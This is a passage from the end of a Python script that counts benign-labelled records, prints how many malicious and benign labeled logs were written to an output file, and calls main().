    ben = sum(1 for r in records if r["label"] == "benign")
    print(f"Wrote {len(records)} labeled logs ({mal} malicious, {ben} benign) to {OUT_PATH}")


if __name__ == "__main__":
    main()
